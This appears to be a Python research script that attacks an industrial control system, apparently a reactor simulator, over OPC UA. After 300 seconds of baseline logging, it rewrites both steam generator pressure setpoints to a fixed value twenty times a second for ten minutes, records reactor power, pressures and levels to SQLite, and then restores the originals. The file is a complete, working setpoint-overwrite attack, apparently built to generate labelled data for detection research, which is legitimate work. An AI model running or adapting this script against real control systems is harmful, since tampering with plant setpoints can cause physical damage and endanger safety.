import asyncio
import sqlite3
import time
from pathlib import Path
from typing import Dict, Any, List, Tuple

from asyncua import Client
from ans.ans.constants.opcua import get_nodeid, AnalogueInput, AnalogueOutput, DigitalInput, DigitalOutput

OUTPUT_DIR = Path("values")
OUTPUT_DB_PATH = OUTPUT_DIR / "attack_steam_generator_overwrite.db"

ATTACK_KEY = {
    AnalogueInput.CTRL_SG1PressSetpoint,
    AnalogueInput.CTRL_SG2PressSetpoint,
}
ATTACK_TARGET_VALUE = 6.5e6

COLLECT_KEY = {
    AnalogueInput.CTRL_SG1PressSetpoint,
    AnalogueInput.CTRL_SG2PressSetpoint,
    AnalogueOutput.RX_ReactorPower,
    AnalogueOutput.SG1_Press,
    AnalogueOutput.SG2_Press,
    AnalogueOutput.SG1_Level,
    AnalogueOutput.SG2_Level,
}

PRE_ATTACK_SECONDS = 300
ATTACK_DURATION = 600
POST_ATTACK_SECONDS = 300
ATTACK_RATE = 20 
POLL_INTERVAL_SECONDS = 2

_DB_CONN: sqlite3.Connection | None = None


def _init_db() -> sqlite3.Connection:
    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    conn = sqlite3.connect(str(OUTPUT_DB_PATH))
    conn.execute(
        """
        CREATE TABLE IF NOT EXISTS samples (
            ts REAL,
            phase TEXT,
            ctrl_sg1_set REAL,
            ctrl_sg2_set REAL,
            rx_power REAL,
            sg1_press REAL,
            sg2_press REAL,
            sg1_level REAL,
            sg2_level REAL
        )
        """
    )
    conn.commit()
    return conn


def _log_sample(
    phase: str,
    ts: float,
    ctrl_sg1_set: float,
    ctrl_sg2_set: float,
    rx_power: float,
    sg1_press: float,
    sg2_press: float,
    sg1_level: float,
    sg2_level: float,
) -> None:
    global _DB_CONN
    if _DB_CONN is None:
        return
    _DB_CONN.execute(
        "INSERT INTO samples VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)",
        (
            ts,
            phase,
            ctrl_sg1_set,
            ctrl_sg2_set,
            rx_power,
            sg1_press,
            sg2_press,
            sg1_level,
            sg2_level,
        ),
    )
    _DB_CONN.commit()


async def _write_node(node, value) -> bool:
    try:
        await node.write_value(value)
        return True
    except Exception:
        return False


async def _attack_writer(
    attack_nodes: List[Tuple[str, object]],
    value: float,
    duration: float,
    rate: float,
    originals: Dict[str, Any],
) -> None:
    # Periodically overwrite the SG pressure setpoints during the attack window
    interval = 1.0 / rate
    loop = asyncio.get_event_loop()
    end = loop.time() + duration

    try:
        while end is None or loop.time() < end:
            for nid, node in attack_nodes:
                await _write_node(node, value)
            await asyncio.sleep(interval)
    finally:
        # Restore original SG pressure setpoints at the end
        for nid, node in attack_nodes:
            orig = originals.get(nid)
            if orig is not None:
                await _write_node(node, orig)


async def main() -> None:
    global _DB_CONN
    _DB_CONN = _init_db()

    async with Client(url="opc.tcp://10.2.1.10:53530/") as client:
        await client.load_data_type_definitions()

        groups = [AnalogueInput, AnalogueOutput, DigitalInput, DigitalOutput]

        attack_keys = set(ATTACK_KEY)

        attack_nodeids: List[str] = []
        collect_nodeids: List[str] = []

        for group in groups:
            for e in group:
                try:
                    nid = get_nodeid(e)
                except Exception:
                    continue

                if e in attack_keys:
                    attack_nodeids.append(nid)
                if e in COLLECT_KEY:
                    collect_nodeids.append(nid)

        attack_nodes = [(nid, client.get_node(nid)) for nid in attack_nodeids]
        collect_nodes = [(nid, client.get_node(nid)) for nid in collect_nodeids]

        # Snapshot original SG setpoints so they can be restored
        originals: Dict[str, Any] = {}
        for nid, node in attack_nodes:
            try:
                originals[nid] = await node.read_value()
            except Exception:
                originals[nid] = None

        loop = asyncio.get_event_loop()

        # Pre-attack phase: just loggin, no writes
        pre_end = loop.time() + PRE_ATTACK_SECONDS
        while loop.time() < pre_end:
            values: Dict[str, Any] = {}
            for nid, node in collect_nodes:
                try:
                    values[nid] = await node.read_value()
                except Exception:
                    values[nid] = None

            ctrl_sg1 = float(values.get(get_nodeid(AnalogueInput.CTRL_SG1PressSetpoint), 0.0) or 0.0)
            ctrl_sg2 = float(values.get(get_nodeid(AnalogueInput.CTRL_SG2PressSetpoint), 0.0) or 0.0)
            rx_power = float(values.get(get_nodeid(AnalogueOutput.RX_ReactorPower), 0.0) or 0.0)
            sg1_press = float(values.get(get_nodeid(AnalogueOutput.SG1_Press), 0.0) or 0.0)
            sg2_press = float(values.get(get_nodeid(AnalogueOutput.SG2_Press), 0.0) or 0.0)
            sg1_level = float(values.get(get_nodeid(AnalogueOutput.SG1_Level), 0.0) or 0.0)
            sg2_level = float(values.get(get_nodeid(AnalogueOutput.SG2_Level), 0.0) or 0.0)

            _log_sample("pre", time.time(), ctrl_sg1, ctrl_sg2, rx_power, sg1_press, sg2_press, sg1_level, sg2_level)

            await asyncio.sleep(POLL_INTERVAL_SECONDS)

        # Start overwrite attack
        attack_task = asyncio.create_task(
            _attack_writer(attack_nodes, ATTACK_TARGET_VALUE, ATTACK_DURATION, ATTACK_RATE, originals)
        )

        attack_end = loop.time() + ATTACK_DURATION
        while loop.time() < attack_end:
            values: Dict[str, Any] = {}
            for nid, node in collect_nodes:
                try:
                    values[nid] = await node.read_value()
                except Exception:
                    values[nid] = None

            ctrl_sg1 = float(values.get(get_nodeid(AnalogueInput.CTRL_SG1PressSetpoint), 0.0) or 0.0)
            ctrl_sg2 = float(values.get(get_nodeid(AnalogueInput.CTRL_SG2PressSetpoint), 0.0) or 0.0)
            rx_power = float(values.get(get_nodeid(AnalogueOutput.RX_ReactorPower), 0.0) or 0.0)
            sg1_press = float(values.get(get_nodeid(AnalogueOutput.SG1_Press), 0.0) or 0.0)
            sg2_press = float(values.get(get_nodeid(AnalogueOutput.SG2_Press), 0.0) or 0.0)
            sg1_level = float(values.get(get_nodeid(AnalogueOutput.SG1_Level), 0.0) or 0.0)
            sg2_level = float(values.get(get_nodeid(AnalogueOutput.SG2_Level), 0.0) or 0.0)

            _log_sample("attack", time.time(), ctrl_sg1, ctrl_sg2, rx_power, sg1_press, sg2_press, sg1_level, sg2_level)

            await asyncio.sleep(POLL_INTERVAL_SECONDS)

        await attack_task

        post_end = loop.time() + POST_ATTACK_SECONDS
        while loop.time() < post_end:
            values: Dict[str, Any] = {}
            for nid, node in collect_nodes:
                try:
                    values[nid] = await node.read_value()
                except Exception:
                    values[nid] = None

            ctrl_sg1 = float(values.get(get_nodeid(AnalogueInput.CTRL_SG1PressSetpoint), 0.0) or 0.0)
            ctrl_sg2 = float(values.get(get_nodeid(AnalogueInput.CTRL_SG2PressSetpoint), 0.0) or 0.0)
            rx_power = float(values.get(get_nodeid(AnalogueOutput.RX_ReactorPower), 0.0) or 0.0)
            sg1_press = float(values.get(get_nodeid(AnalogueOutput.SG1_Press), 0.0) or 0.0)
            sg2_press = float(values.get(get_nodeid(AnalogueOutput.SG2_Press), 0.0) or 0.0)
            sg1_level = float(values.get(get_nodeid(AnalogueOutput.SG1_Level), 0.0) or 0.0)
            sg2_level = float(values.get(get_nodeid(AnalogueOutput.SG2_Level), 0.0) or 0.0)

            _log_sample("post", time.time(), ctrl_sg1, ctrl_sg2, rx_power, sg1_press, sg2_press, sg1_level, sg2_level)

            await asyncio.sleep(POLL_INTERVAL_SECONDS)

    if _DB_CONN is not None:
        _DB_CONN.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("Interrupted")